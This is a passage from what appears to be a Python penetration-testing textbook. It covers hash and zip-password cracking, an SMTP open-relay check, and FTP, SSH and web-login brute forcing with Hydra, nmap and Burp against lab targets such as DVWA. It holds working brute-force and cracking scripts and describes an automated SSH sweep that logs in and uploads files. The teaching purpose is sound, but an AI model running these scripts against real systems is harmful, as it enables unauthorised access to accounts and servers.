11.  hash_file = input("Name of Hashes File ? ")
12.  wordlist = input("Name of Wordlist file ")
13.  try:
14.  hashdocument = open(hash_file,"r")
15.  except  IOError:
16.  print ("Wrong file name.")
17.  input()
18.  sys.exit()

20.  else:
21.  crack = hashdocument.readline()
22.  crack = crack.replace("\n", (""))

24.  try:
25.  wordlistfile = open(wordlist,"r")
26.  except  IOError:
27.  print ("Wrong file name.")
28.  input()
29.  sys.exit()

In the first part of our preceding code, we imported three modules; two of them are essential: (hashlib) which deals with many hash secure and algorithms, and (sys) which deals with Python run-time environment. The last one is (colorama) which is an optional module to give us colored printed results.

In line 8, we had to create a (md5crack()) function that will have variables and arguments needed to crack MD5 hashes. In line 10, we called out the type of algorithm (hashlib.md5()) that needs to be cracked and set to md5crack variable. In line 11, we had to write (print ("")) which is used if you want to print a break-line. Furthermore, in lines 11 and 12, we asked the user to use the name of the text file that contains the hash and the name of the list file that contains passwords. Then we used (try) that tests our code for any errors and (expect) that handles any kind of errors.

In line 15, we wrote a function to open the hash file (and in this case, the hash file must be in the same folder of the code). If the hash file is in another folder, then you should mention the path of that file.

From lines 16 to 18, we used (Except IOError) which deals with file reading error, and the program should exist in line 19 in case the program received a wrong file name.

In line 22, if we input the hash file name correctly, it will read the lines or the hashes inside our text file. In line 23, we read everything inside the file as a single string and removed any new lines. From lines 25 to 30, we implement the same logic for the word-list file as both need to be read by our code so that our script can compare them:

1.  else:
2.  pass
3.  for line in  wordlistfile:
4.  md5crack = hashlib.md5()
5.  line = line.replace("\n", (""))
6.  md5crack.update(line.encode('utf-8'))
7.  word_hash = md5crack.hexdigest()
8.  if  word_hash==crack:
9.  print ("")
10.  print (Fore.BLUE + "Great! The word match to the given hash is", line)
11.  sys.exit()
12.  else:
13.  print ("The hash given does not Match to any word in the wordlist.")
14.  sys.exit()

16.  print ("MD5 Crack"), md5crack()

The actual cracking occurred in the second part of our script. In line 34, we used the for loop for (wordlistfile) which reads our passwords list, while in line 35 we called out the algorithm type. In line 36, we read the file as a string and removed new lines.

In line 37, (md5crack.update) means it is updating the hash object which updates the hash input by adding a new string, while the second part of the line (line.encode "utf-8") converts Unicode strings into bytes.

In line 38, we got our string, which is the hash digest, as a hex string that needs to be encoded to a byte stream. In line 39, we used Python’s if condition and compared whether the passwords in the list are equal (==) to our hash. If they are, then it prints out the results, but if the comparison shows no match (else), it will print out indicating that the hash does not exist on our list. Finally, in line 47 we print out our function:

![](images/Figure_2.11.png)

Figure 2.11: Part 1 – Script Crack MD5 using the word list

We now created two text files: One contains the hash that needs to be cracked, and the other one is our password list:

![](images/Figure_2.12.png)

Figure 2.12: Part 2 - Script Crack MD5 using the word list

As we can see in our script’s output, we got a match and the script gave us the result that our hash is equivalent to the word password.

[Crack SHA1 with Python](#contents.xhtml_sc4_109a)

Now we are going to create a Python script that cracks the SHA1 hashes based on the word list. This time the script logic will be different from our previous MD5 script. The script will take the hash as an input, and try this time to connect to an online word list and find a match of our hash:

1.  from  urllib.request  import  urlopen
2.  import  hashlib

4.  hashsha1 = input("Enter your Hash .\n>")
5.  wordlist = input("Enter your wordlist url: ")
6.  allw = str(urlopen(wordlist).read(), 'utf-8')

8.  for crack in  allw.split('\n'):
9.  hashcrack = hashlib.sha1(bytes(crack, 'utf-8')).hexdigest()
10.  if  hashcrack == hashsha1:
11.  print("Password Found ", str(crack))
12.  quit()
13.  elif  hashcrack != hashsha1:
14.  print("Password crack ",str(crack)," not found ")
15.  print("Please Choose another wordlist and try again.")

In our script, we import our module (urllib) which handles all types of communication requests to HTTP and HTTPS so we can read URLs from the internet and import (hashlib). In lines 5 and 6, we ask the users to enter the hash value and the online word list. In line 7, we use (urlopen) to read the world list, and by using utf-8, we convert strings to bytes.

The second part starts from line 9, where we use the (for loop) and (split) methods to split strings into a list. In line 10, we use (hashlib. sha1) to pick our encoding algorithm and then use (.hexdigest), which takes our string, which is the hash digest, and converts it into a hex string that needs to be encoded to a byte stream.

Starting from line 11, we use Python’s (if) condition; if our hash exists in the word list, we print out the results. If it is not found (  ), it will print out indicating that the hash does not exist in the wordlist:

![](images/Figure_2.13.png)

Figure 2.13: Script crack SHA1 hashes using the word list

When we run our script and put our SHA1 hash and our online word list link, the script will connect to the online world list and return with the result that our hash was found, which is the password.

[Crack protected zip files](#contents.xhtml_sc4_110a)

We often store very important and sensitive files in our storage devices or share those files through the mail. Protecting those files is highly needed to prevent attackers from gaining access to those files or share with other people securely. There are many ways to protect those files. One of these ways is to zip the files and secure them with a password, but using a weak password allows malicious users who gain access to our system and steal those files to crack them by using brute-force attacks and the word list. We are going to create a Python script that can conduct a brute force attack against protected zip files:

1.  import  zipfile
2.  import  colorama
3.  from  colorama  import Fore, Back, Style
4.  from threading import Thread

6.  print ("Zip Brute Force Attack")

8.  def  zip_crack(zipsec, password):
9.  try:
10.  password = bytes(password.encode('utf-8'))
11.  zipsec.extractall(pwd=password)
12.  print (Fore.GREEN + "[*] Password Found: ", str(password))
13.  except:
14.  pass

Here, we imported our main modules. The first module is (zipfile) which reads, creates, and extracts the zip files. The second main module is (threading) which allows us to run multiple operations at the same time. Finally, the last optional module (colorma) is for colored input. In line 8, we printed out the script’s name and its functions.

Starting from line 10, we created our first function (zip_crack), which has two arguments (zipsec and password) to extract our zip-protected file using passwords from our dictionary list. We used (try) to test our code, while in line 12, we set a password variable to encode strings to bytes by using (encode). Python 3 uses utf-8 encoding by default. In line 13, we used (extractall) function to extract our protected zip file using the password given from the list - if it exists - and finally printed out the password on the Terminal:

1.  def  Main():
2.  zipname = input("Name of Hash file: ")
3.  pname = input("Name of Password file: ")
4.  if (zipname == None) | (pname == None):
5.  print (Fore.Red + "Wrong File Name")
6.  exit(0)
7.  else:
8.  pass

10.  zipsec = zipfile.ZipFile(zipname)
11.  passFile = open(pname)

13.  for line in  passFile.readlines():
14.  password = line.strip('\n')
15.  thr = Thread(target=zip_crack, args=(zipsec, password))
16.  thr.start()

18.  if __name__ == '__main__':
19.  Main()

In the second part of our script, we created our second function (Main). From lines 19 to 20, we asked the user to input the zip file name and dictionary name, while from lines 21 to 25, we used the (if) condition. If the file name input was empty, the script would exist as blank, indicating that there is no input; (else pass) means the script will continue the execution.

Starting from line 27, we set the (zipsec) variable to handle the extraction of the zip file, along with the password, from the first part of our script to specify zipfile method and point to our input of the zip file name. In line 28, we read the dictionary list that we already gave an input (pname).

In line 30, we used (for loop) and read lines or dictionary file, while in line 31, we used (line.strip) to remove newlines. In lines 32 and 33, we used threading to be able to run (zip_crack) function with the two arguments (zipsec and password) simultaneously. Finally, in lines 35 to 36, all the code above in the script is executed:

![](images/Figure_2.14.png)

Figure 2.14: Script Crack zip-protected file

The result of our code execution is shown previously. Here, we gave the zip the protected file name, as well as the dictionary list name, and the result was that the password was found in our list, and our script used that password to extract our protected zip files.

[Conclusion](#contents.xhtml_sc2_111a)

In this chapter, we learned about the different types of encryptions like the difference between encoding, encryption, hashing, and obfuscation. We now know the strengths and the weaknesses of each of them. Then we learned about the difference between offline and online credential attacks, along with the methods and tools the hackers use to attack each of them. In the second part, we learned how to create a Python script that can generate usernames and passwords that can be used in brute-force attacks. We then learned to create another Python script to attack the MD5 and SHA1 hashes, and finally, we learned how to use Python to crack the zip-protected files.

In the next chapter, we will learn how to use Python to attack different services such as SSH, FTP, and web authentications.

[General questions](#contents.xhtml_sc2_112a)

1.  Symmetric encryption uses two keys to encrypt and decrypt data using public and private keys. True/false
2.  AES128 and AES256 are examples of asymmetric encryption. True/false
3.  Mask attack is being used to attack hashes that are stored in the SAM file. True/false
4.  Hashing always has a fixed length whether the credentials have few or many characters. True/false

[Programming questions](#contents.xhtml_sc2_113a)

1.  Random modules contain various constants of strings based on ASCII. True/false
2.  file = open(“/root/wordlist.txt”, “r”) python command is used to write files. True/false
3.  (encode utf-8) converts Unicode strings into bytes. True/false
4.  file.readlines() removes newlines. True/false

[Programming challenge](#contents.xhtml_sc2_114a)

You have successfully exploited a website abusing SQL injection vulnerability and extracted all hashes from the database. Through hash identifiers, you find out SHA256 hashes, and create a Python script that can crack SAH256 hashes using the dictionary.

[Answers](#contents.xhtml_sc3_115a)

General questions:

1.  False
2.  False
3.  False
4.  True

Programming questions:

1.  False
2.  False
3.  False
4.  False

[Further readings](#contents.xhtml_sc2_116a)

*   Symmetric encryption: [https://www.sciencedirect.com/topics/computerscience/](https://www.sciencedirect.com/topics/computerscience/)
*   Asymmetric encryption: [https://www.sciencedirect.com/topics/computerscience/](https://www.sciencedirect.com/topics/computerscience/)
*   ASCII table: [http://www.asciitable.com/](http://www.asciitable.com/)
*   Obfuscation techniques: [https://core.ac.uk/download/pdf/82023211.pdf](https://core.ac.uk/download/pdf/82023211.pdf)
*   Hashlib module: [https://docs.python.org/3/library/hashlib.htm](https://docs.python.org/3/library/hashlib.html)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 3Service and Applications Brute Forcing with Python](#contents.xhtml_ch03a)

[Introduction](#contents.xhtml_sc2_117a)

In this chapter, we will learn how to crack FTP and web login pages using famous tools such as Hydra and Burp Suite, attack online services such as FTP, SMTP, SSH, and web broken authentication using Python, and create our script along with how to add any functions needed in that script. We will use the brute force attack based on a list of words to attack those services which abuse through weak or common passwords.

[Structure](#contents.xhtml_sc2_118a)

In this chapter, we will cover the following topics:

*   Services brute forcing
*   SMTP brute forcing
*   FTP brute force attack
*   SSH brute force attack
*   Web broken authentication

[Objectives](#contents.xhtml_sc2_119a)

By the end of this chapter, you will understand the concept of brute forcing, what SMTP service is, understand the SMTP protocol commands, and how to communicate with the SMTP server. In the practical part, you will be able to create a Python script to identify SMTP Open Relay. You will understand how to use a Hydra tool to brute force an FTP server. You will be able to create a Python script to brute-force FTP using the dictionary and able to brute-force SSH using the dictionary. In the last part of the chapter, you will be able to use the Burp Suite tool to brute force web applications and create a Python script to brute force the login page of the web application.

[Services brute forcing](#contents.xhtml_sc2_120a)

Attacking online services can occur in many ways; one of these ways is attacking services authentication. Usually, when a company sets up a new service or application, they keep the username as default, and they only change the password. However, changing the password does not always follow the security policy; in many cases, they use common or weak passwords, which makes those services vulnerable to brute force attacks.

[SMTP brute forcing](#contents.xhtml_sc2_121a)

We will start by explaining how the Simple Mail Transfer Protocol (SMTP) server works so we can learn and understand what commands we should send through Python.

SMTP commands are used to connect to the SMTP server. We will also learn about more feature commands that are supported by the SMTP server, which are called Extended SMTP (ESMTP):

*   Hello: When a client attempts to connect to the SMTP server, it sends a (Hello) command to identify itself and establishes a connection to the SMTP server (.EHLO). Here is a command that acts like HELLO and notifies the SMTP server that the client wants to use the ESMTP protocol.
*   MAIL FROM: It conveys the sender’s email address to the server. If the server accepts the email address, it will reply with code 250 reply OK.
*   RCPT TO: It conveys to the server the recipient’s email address, and you can add many recipients’ email addresses.
*   DATA: It is responsible for delivering attachments, message content, message body, and so on.
*   RSET: This command will abort the message-sending process, which means that the connection will not be closed.
*   QUIT: It will be responsible for closing the connection.
*   VRFY: This command will be sent from the client to the server to verify if the username exists on the SMTP server or not. The VRFY command is not recommended to be allowed from the SMTP servers as it allows the attacker to remotely enumerate usernames.
*   EXPN: This command also acts like VRFY, but it is used to verify a list of usernames, not only one username, every time.
*   NOOP: This command is sent by the client to ensure the connection to the server is still open.
*   AUTH: This command allows the clients to authenticate their credentials in the SMTP server.
*   STARTTLS: The connection between the client and server in SMTP usually uses plain text that can be easily detected. So, the STARTTLS command allows the client to use Transport Layer Security (TLS) to ensure secure communication.
*   SIZE: This command will allow the client to inform the server of the sent size of the message, and the server will use that command as well to inform the client about the maximum sent size of the message.

One of the attacks that have been discovered in SMTP protocol and affect SMTP servers is (SMTP OPENRELAY). Open Relay is a configuration in SMTP servers that allows anyone to remotely send emails through it, not only known users. Attackers use that vulnerability to send phishing emails, so users will receive spoofed emails in the mail inbox.

*   TIP: You can install any available free SMTP server online on your Windows machine. Mercury SMTP server or SurgeMail will allow you to understand every function on the SMTP server and configure it easily.

SMTP protocol commands are used to verify the existence of this vulnerability in any SMTP server. There is an NSE script in NMAP that we can use to check if the SMTP server is vulnerable or not. We can use the nmap –script "smtp-*" [target]. These scripts can perform a variety of tasks, including testing for open relays, extracting information such as supported commands, and checking for vulnerabilities specific to SMTP servers. The Nmap NSE script for Open Relay is nmap -sV --script smtp-open-relay -v <target>, as shown in the following figure:

![](images/Figure_3.1_(a).png)

Figure 3.1 (a): Part 1 - NMAP script scan for SMTP Open Relay

As we can see in [Figure 3.1 (a)](#ch03.xhtml_fig3-1a), we have run the nmap command nmap -sV --script smtp-open-relay -v <target> that identifies Open Relay on the target host.

The NMAP NSE script examines OpenRelay through several tests (16). If it is vulnerable, it will yield the result "Server is an OpenRelay". So, let us create a sample Python script to check the SMTP server for OpenRelay and understand how it works in the background. Refer to the following figure:

1.  import smtplib
2.  import email.utils
3.  from email.mime.text import MIMEText

5.  ip = input("Enter Target IP: ")
6.  port = input("Enter Target Port: ")
7.  mf = ("victim@domain.com")
8.  rt = ("victim1@domain.com")
9.  relay = MIMEText('Test Open Relay ')
10.  relay['To'] = email.utils.formataddr(('RCPT TO:', rt))
11.  relay['From'] = email.utils.formataddr(('Mail From:', mf))

13.  server = smtplib.SMTP(ip, port)
14.  server.set_debuglevel(True) # show communication with the server
15.  try:
16.  server.sendmail(mf, [rt], relay.as_string())
17.  print ("Vulnerable to Open Relay")
18.  except:
19.  print ("Not Vulnerable to Open Relay")
20.  server.quit()

As we can see in the above code, we have imported a (Smtblib) module that handles all communication features between SMTP clients and servers: Such as sending or receiving emails, authentication, and running SMTP server commands.

We imported the (email.mime.text) module, which allows us to send more fancy emails that have features through SMTP, like emails with attachments or HTML code or hyperlinks. The Multipurpose Internet Mail Extensions (MIME) is the most used email type that allows us to combine HTML and plain text. We have added text as not all emails can display HTML content, so we used text emails.

From lines 5 to 8, we ask the user to mention the target address and port since SMTP can be run in any other port rather than the default port 25, and we put the sender and the recipient email addresses.

From lines 9 to 11, we use (email.utils.formataddr), which takes two tuples: The command that will be sent to the SMTP server and the email address. In line 13, we use (smtplib.smtp) to connect to the target host with the port we entered. In line 14, we set debug to True to see the communication between our script and the SMTP server.

From lines 15 to 20, we use (try) to test our code and send the sender and recipient emails using the relay function and send them as a string: If they are vulnerable, it will show on the screen.

If the targeted SMTP server is configured to ban relay, the response will be "relaying blocked" with error code 550, as shown in the following screenshot:

![](images/Figure_3.1_(b).png)

Figure 3.1 (b): Script used for scanning SMTP Open Relay

If the SMTP server is vulnerable to OpenRelay, the response code will be 220 when you send the (rcpt to), as we see in the following screenshot:

![](images/Figure_3.1_(c).png)

Figure 3.1 (c): - Script used for scanning SMTP Open Relay

As we can see, the connection between our script and the SMTP server occurs because we allow debugging in our script. When we connect to the SMTP server, it replies with a function that we can use (like AUTH LOGIN – ETRN-, and so on), then it sends both the sender and recipient emails and replies with 250 codes, which signifies their acceptance by the mail server; and finally, we send (DATA).

[FTP brute force attack](#contents.xhtml_sc2_122a)

File Transfer Protocol (FTP) is one of the most used services by companies, as it is one of the standard network protocols that is used to transfer files between hosts. Those hosts can be two computers or two servers. FTP is based on a client-server, so the user connects to the server using the FTP client. =The FTP server can be accessed through the network level using port 21 (the default port of FTP) or through port 80 if the FTP allows using web access. FTP is one of the first services the hacker looks for to gain access to sensitive files.

Before we move to create our Python script that brute forces FTP servers, we are going to see what existing tools support the brute force FTP servers. For that, we are going to use one of the most famous tools that support brute force attacks, which is called (HYDRA) and is supported by Kali Linux.

The following example shows a dictionary attack against an FTP server using the Hydra tool:

![](images/Figure_3.2.png)

Figure 3.2: Attack FTP server using Hydra

As we can see, we used Hydra -l admin, specified the username admin –P, and mentioned the dictionary list -v for verbose mode and the target FTP server. So, let us identify an open service on a target host. We are going to use nmap scan, nmap -PN -sS -sV -T4 192.168.25.131. Nmap skipping host discovery (-pn), using SYN scan (-sS) and using version scan (-sV). -T4 is a timing template (higher is faster). Refer to the following figure:

![](images/Figure_3.3.png)

Figure 3.3: NMPA port Scan using SYN Scan

The results show that the target host is using the Xlight FTP server. So, let us create a Python script that can launch a Brute-Force attack on the Xlight FTP server based on the word list.

First, we need to import the necessary modules. We are going to import the (ftplib) module that handles all FTP communication. Also, we need to import sys which is a built-in module that can deal with system files, as we need to attach our password list and socket module so we can test port status and (colorama), which gives colored results in case the correct password was found. Refer to the following code:

1.  #!/usr/bin/env python3
2.  import ftplib
3.  import sys
4.  import socket
5.  from colorama import Fore, Back, Style

7.  victim=sys.argv[1]
8.  listfile=sys.argv[2]

10.  def  scanner():
11.  sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
12.  status = sock.connect_ex((victim, 21))
13.  if status == 0:
14.  print (Fore.BLUE + "Port is Opne")
15.  sock.close()
16.  else:
17.  print ("Port is Closed")
18.  sys.exit()

After we have imported all our modules, we set the victim variable to (sys.argv), which is a command-line argument that is passed to our Python script. As we can see, we have set two arguments: victim and (listfile). Before we brute force the FTP server, we need to check if the port is open or not. Therefore, we have created a function called (def scanner()).

In line 11, we define the socket, which sends messages across the networks, and (AF.INET), which represents domains like www.domain.com or IPV4, like 127.0.0.1. The second part is the default (SOCK_STRAM). We will talk about networking using Python in more detail in [Chapter 4](#ch04.xhtml), Services Identifications: Ports and Banner.

In line 12, we try to connect to port 21, which assigns to the FTP service. From line 13 to line 15, we check if the port is open to continue the script. Also, from line 16 to line 18, if the port is closed, we terminate the script running by (sys.exit()), as shown in the following code:

1.  def  dictionary(target,listfile):
2.  try:
3.  passfile=open(listfile,'r')
4.  for password in passfile.readlines():
5.  attackftp(target,password)
6.  except Exception as f:
7.  print(f)

We created another function with two arguments (def dictionary(target,listfile)), and then line 22 sets the (passfile) variable to load the password list, which will be given by the user, and read the lines of the password file. In line 24, we pass the target and the password to the next function, and then we must mention (except Exception), which means handling all kinds of errors. Refer to the following code:

1.  def  attackftp(target,listfile):
2.  try:
3.  ftp=ftplib.FTP(target)
4.  user = 'admin'
5.  password=listfile.strip('\r').strip('\n')
6.  print(Fore.RED + 'Attacking with: '+user+" "+password)
7.  ftp.login(user,password)
8.  ftp.quit()
9.  print(Fore.GREEN + 'Login credentials found: '+user+" "+password)
10.  return(user,listfile)
11.  except Exception as f:
12.  print("Worng credentials.")
13.  return(None,None)

15.  scanner()
16.  dictionary(victim,listfile)

The last function that launches the actual attack is in line 31, where we set the ftp variable to ftblib.FTP acts as the FTP client side, along with mentioning the target that it needs to connect to. Afterward, the user needs to be specified as an admin if it is the default username of the targeted FTP server.

In line 33, remove the white space, including carriage return and newline, from the password file, and pass them to ftp.logn(). Check the credentials’ validity, print out the correct credentials if they are found, and finally call the two functions: scanner() to be run first to check port status, and then the dictionary function, which reads the password file and passes it to attackftp() function, as shown in the following figure:

![](images/Figure_3.4.png)

Figure 3.4: Script attack FTP server using dictionary

As we can see, we have mentioned the IP address of the target file in the first argument and the password list in the second argument. The script starts to check the port status and then tries every password on the list with the user admin until it finds the correct credentials.

[SSH brute force attack](#contents.xhtml_sc2_123a)

Secure Shell (SSH) Protocol provides secure communication among different networks internally or remotely. It was designed to be a replacement for Telnet protocol. SSH is one of the protocols that is targeted by attackers; one of these attacks is the brute force attack.

Before we learn how to crack SSH using Python, we will learn about different SSH authentication methods. There are many methods of SSH authentication, but we are going to talk about the most popular methods:

*   Public key authentication: This method is based on public key authentication on both the client and server. This method requires the client to have a key pair. This key is generated by asymmetric encryption such as RSA or DSA.

    The first step of the process is: The client sends the public key to the server. If the key is listed on the server side, the client sends the data to the server using a private key along with the public key.

*   Password authentication: It is the basic method of authentication that requires the user to use credentials for authentication.
*   Host-based authentication: This method of authentication is based on a whitelist that allows access only to certain hosts. The server has a list of public keys of allowed hosts. So, if any other host uses its public key, it will not authenticate.
*   Keyboard authentication: It is based on a human operator as a client. When a client connects to a server, a prompt in the form of questions is presented, and so the client answers each prompt. Note that questions are virtually unlimited.

Now we will create a script that can brute force the SSH server using a password list. The script will be divided into many parts so we can understand each line of our code, as shown in the following code:

1.  from pexpect import pxssh
2.  from threading import *
3.  import time

6.  thost = input ("Enter Target IP: ")
7.  PassFile = input ("Enter List Name: ")
8.  user = input("Enter Username: ")
9.  fn = open(PassFile, 'r')
10.  Found = False

13.  def  connect(thost, user, password):
14.  global Found
15.  try:
16.  s= pxssh.pxssh()
17.  s.login(thost, user, password)
18.  s.force_password = True
19.  print("[+] Password Found: " + password)
20.  Found = True
21.  exit()
22.  except Exception as e:
23.  print ("Not Found")

In the first part of the script, we import (pexpect), which is a module that controls and automates other programs or services like SSH, FTP, Telnet, and so on. Since we want to deal with SSH only, we import the sub-package (pxssh) from the pexpect module, along with (threading); and run many functions at the same time. Finally, we import (time) if we want to set the time in seconds between each connection to the remote SSH.

From lines 6 to 8, we make an input to allow user input to provide the script with the necessary parameters it needs to run, such as the target IP address, the password list, and the username (root) or (admin), which is usually left by default.

In line 9, we read the password file which we provided. In line 10, we set (Found) to (false), which is indicated by a Boolean variable that keeps the following password or characters that we are searching for. We set it to False by default, but once the password is found, we will change it to (True).

In line 13, we create a function called (connect) which takes three arguments (thost, username, and password). In line 14, we set (Found) to the global variable, which can be accessed inside or outside the function. In line 15, we use try-except to test our code.

In line 16, we set (s) to (pxssh.pxssh) when handling SSH connections, and it also uses a shell prompt with the target host. In line 17, we use pxssh to log in using a username and password.

In line 18, we will disable public key authentication and force authentication with a password. In line 19, we print out the password if it is found. In line 20, we turn the global variable to true. Finally, in lines 21 and 23, we add an exception and exit if the password is not found. Refer to the following figure:

![](images/Figure_3.5.png)

Figure 3.5: Script attack SSH server using dictionary

As we can see, we entered the target IP address, the password list, and the username, and the script was successfully able to find the target SSH password.

We will use another famous Python module (paramiko) that is used to connect to SSH and execute commands after being connected. The script from lines 13 to 22, will scan a range of IP addresses for an open SSH service that is using port 22 by default. Then we provide the credentials we have found in our previous script that brute force SSH.

The script we are going to create will automate both the process of checking every IP address inside the network for open SSH service and the process of uploading a remote shell in every open SSH service. We are going to separate the code into many parts so we can understand every line in our script, as shown:

![](images/Figure_3.6_(a).png)

Figure 3.6 (a): Automated script attack SSH server using dictionary – Imported functions

In [Figure 3.6 (a)](#ch03.xhtml_fig3-6a), in the first line, we have written (#!/usr/bin/python3), which informs the operating system of the interpreter’s location in case you installed many versions of Python. From lines 3 to 8, we imported the modules we are going to use. The first module is (os), which handles many functions of reading, writing, and saving files on disk. The second module is (re), which provides the regular expressions regex or regexp, which use special characters that help in specific pattern searches. Regular expressions use the backslash character (\), which allows us to use special characters without invoking their special meaning, as we cannot mix between Unicode strings (str) and 8-bit strings (bytes).

We imported the time module so we can set the time between each connection to the remote host, sys, which deals with Python run-time environment, and socket, which deals with network connection under TCP and ICMP. We will talk more about this module in [Chapter 4](#ch04.xhtml), Python Services Identifications - Ports and Banner, which teaches how to identify and attack network ports and Banners. The following figure shows the automated script attack:

![](images/Figure_3.6_(b).png)

Figure 3.6 (b): Automated script attack SSH server using dictionary

In lines 11 and 12, we included the login details that we discovered by running our prior script, which forcibly gained access to the SSH service as shown in [Figure 3.5](#ch03.xhtml_fig3-5). Then, in line 14, we inserted a remark to explain what the subsequent section of our code is intended to accomplish.

In line 15, we set the lifeline variable to re.compile, which compiles the regular expression pattern into a regular expression object that is used for matching; the (r), in this case, is a string prefix that is related to strings, not to regex. We use (r) to prevent Python from using a backslash character as an escape character. In line 16 [Figure 3.6(b)](#ch03.xhtml_fig3-6b), we set the report as a variable to the response we want to receive when we start scanning for live SSH.

In summary, these lines of code establish several variables and a regular expression pattern that may be utilized later in the script. The USER and PASS could be used for authentication purposes, while the lifeline regular expression could be used to parse responses from some operation. The report tuple may represent possible operation statuses.

![](images/Figure_3.6_(c).png)

Figure 3.6 (c): Automated script attack SSH server using dictionary

In line 18, we use for loop so we can specify the IP address range we want to scan, and in this case, we will mention only the last octet of the IP address. In line 19, we mention the IP address range without the last octet, as it will be provided from line 18, and we put it inside str() as a string.

In line 20, we use the ping method to detect any live IP address, and (-c2) sends two packets only to prevent jamming the network. In line 21, stdout.flush, which is the Python standard out, is buffered (which means it will write everything in the buffer to the Terminal because normally STDOUT is redirected to something other than a Terminal).

Line 22 reads the lines that were generated from the ping method we applied in line 20. From lines 25 to 27, we use (re.findall()) regex, which will return a list of all the matches in a single step and then print the response (line) from line 16 in [Figure 3.6 (d)](#ch03.xhtml_fig3-6d):

![](images/Figure_3.6_(d).png)

Figure 3.6 (d): Automated script attack SSH server using dictionary

In line 28, we set the sock variable to socket.socket(), which handles network connection from a low level. In line 29, we set a timeout between connections (0.5) in seconds. In lines 31 and 32, we try our code and connect to an IP address that is found alive through port 22. In line 34, we used paramiko.SSHClient() to make a connection through SSH and transfer files or execute commands. When we try to connect to any remote SSH, a message stating that the remote server is not informed by this machine will pop up. So, set_missing_host_key_policy() is made for that purpose, as shown:

![](images/Figure_3.6_(e).png)

Figure 3.6 (e): Automated script attack SSH server using dictionary

In line 36, we connect to the remote SSH server with the provided credentials. In line 38, the first part of the line is stdin, ssh_stdout, ssh_stderr, which is part of SSH Client with command passed.

When we execute that part, the response returns as a tuple (stdin, stdout, stderr):

*   stdin is for writing a file, as it can be used for command input.
*   stdout is what gives the command output.
*   stderr shows errors that may occur when we execute our command. If there is no error, nothing will show on the screen.

The second part of the line is client1.exec_command('ls /tmp', which executes our command ls that displays files in the tmp directory once we log in.

In lines 29 to 41, results are generated using ssh_stdout along with any error that occurs when we execute our commands. In lines 42 to 44, we use the SFTP session across an open SSH transport which handles and performs remote file operations, and we choose to transfer passwords.txt to the TMP directory on the remote server. From lines 46 to 49, we close the SFTP session and use it except for any socket error that shows if we find no live IP address in [Figure 3.6(f)](#ch03.xhtml_fig3-6f):

![](images/Figure_3.6_(f).png)

Figure 3.6 (f): Full code - Automated script attack SSH server using dictionary

When we execute our script, the response is as follows:

![](images/Figure_3.6_(g).png)

Figure 3.6 (g): Code execution - Automated script attack SSH server using dictionary

As we saw in the script, we executed our script, and the script started to identify the open SSH on the range of IPs; once it found SSH service, it started brute forcing SSH password using the dictionary.

[Web broken authentication](#contents.xhtml_sc2_124a)

Almost every company in the world develops a new application to show its services and products, and of course, the number of e-commerce websites is growing day by day. Every web application has a login page that enables the developers and authorized personnel to edit and enhance the website in many aspects, like coding, content, and design.

Web application becomes a high target for criminals who want to deliver a message to the (Government or public) sectors or attack those web applications just to show their skills. So, they check the web applications login page and search if those web applications are using weak passwords.

Part of your job as a penetration tester is to check the password complexity while performing a security assessment of internal or external web applications. Before we create a Python script, we will learn how to use Burp Suite to crack web login pages to understand the concept of how cracking web pages’ login works.

TIP: Tools required in that part: at your Windows virtual machine install (XAMPP) https://www.apachefriends.org/download.html, and Damn Vulnerable Web Application (DVWA) http://www.dvwa.co.uk/ and Burp Suite, [https://portswigger.net/burp](https://portswigger.net/burp).

The following steps detail the process of setting up Damn Vulnerable Web App (DVWA) using XAMPP on your local machine. This involves moving the downloaded DVWA to the correct directory, renaming a specific file, and altering a line in that file to set the database password. This setup enables you to work with a deliberately vulnerable web application, useful for learning about web security. The steps are as follows:

1.  After you install XAMPP and download DVWA, move DVWA to C:\xampp\htdocs.
2.  The next step is to go to config.inc.php.dist at C:\xampp\htdocs\DVWA\config and change the name to config.inc.php.
3.  The next step is to open the config file and go to line 20 and change the db password to blank, as it is the default password of phpMyAdmin. Refer to the following figure:

    ![](images/Figure_3.7.png)

    Figure 3.7: DVWA Config page showing the default password is blank

4.  The last step is to open your browser and go to 127.0.0.1/dvwa/setup.php and click on Create database and then go to [http://127.0.0.1/dvwa/login.php](http://127.0.0.1/dvwa/login.php), enter your credentials, username = admin - password = password.
5.  We need to configure our browser to use a proxy. So, open Firefox and go to Options, Network Settings, click on Manual proxy configuration, enter your local IP address (127.0.0.1) and port (8080), and select Use this proxy server for all protocols as in the following screenshot:

    ![](images/Figure_3.8.png)

    Figure 3.8: Proxy configuration

6.  Open you are Burp Suite, go to Proxy | Options, and make sure that the same local IP and port 8080 are marked as in the following screenshot:

    ![](images/Figure_3.9.png)

    Figure 3.9: Burp Suite configuration

7.  Open your DVWA in your browser, log in with your credentials, go to DVWA security, and change DVWA security to Low  to avoid getting blocked when we try to brute force.
8.  One of the security gaps that empowers brute force attacks in web applications is that there is no limit on the number of login attempts, as shown in the following screenshot:

    ![](images/Figure_3.10.png)

    Figure 3.10: DVWA Security Low

9.  If you open the Brute tab on DVWA and try to put any username and password in, the Burb Suite will intercept the request. As we see in the following screenshot, the credentials are submitted using a GET request. Right-click and send the request to the intruder:

    ![](images/Figure_3.11.png)

    Figure 3.11: Burp Suite send request to Intruder

10.  When you go to the Intruder tab, you will see many positions assigned in the payload request. Click on clear (Clean $), and since we only need to assign the position on the password parameter, highlight the password input and click on (Add $) as shown in the following screenshot:

    ![](images/Figure_3.12.png)

    Figure 3.12: Burp Suite modify request parameters

11.  On the Positions tab, we need to set the payload to (1) as we are going to brute force one parameter. If we are to brute both username and password, the payload set will be 2. The payload type will be a simple list, as we will use the password list method. On Payload Options, load your password list as in the following screenshot:

    ![](images/Figure_3.13.png)

    Figure 3.13: Burp Suite Load dictionary in our payload

12.  As shown in the preceding screenshot, we have loaded our sample password list, and now we can click on Start Attack. As we can see in the following screenshot, all requests we sent respond with the same length except for one response that has a different length, which indicates that the right password has been found:

    ![](images/Figure_3.14.png)

    Figure 3.14: Burp Suite intruder attack web authentication

In other applications, the right password can be identified through the response code. For example, when you brute force a login page, all wrong passwords will respond with 302 or 404, and the right password will respond with 200\. However, in our example, all responses are in 200, and that is why we identified through response length. We can use the same method in POST requests.

Now we will create a Python script that can brute force web applications’ login pages. We will separate the script into many parts so we can understand the steps of how the code and its functions will be written:

1.  #!/usr/bin/env python3

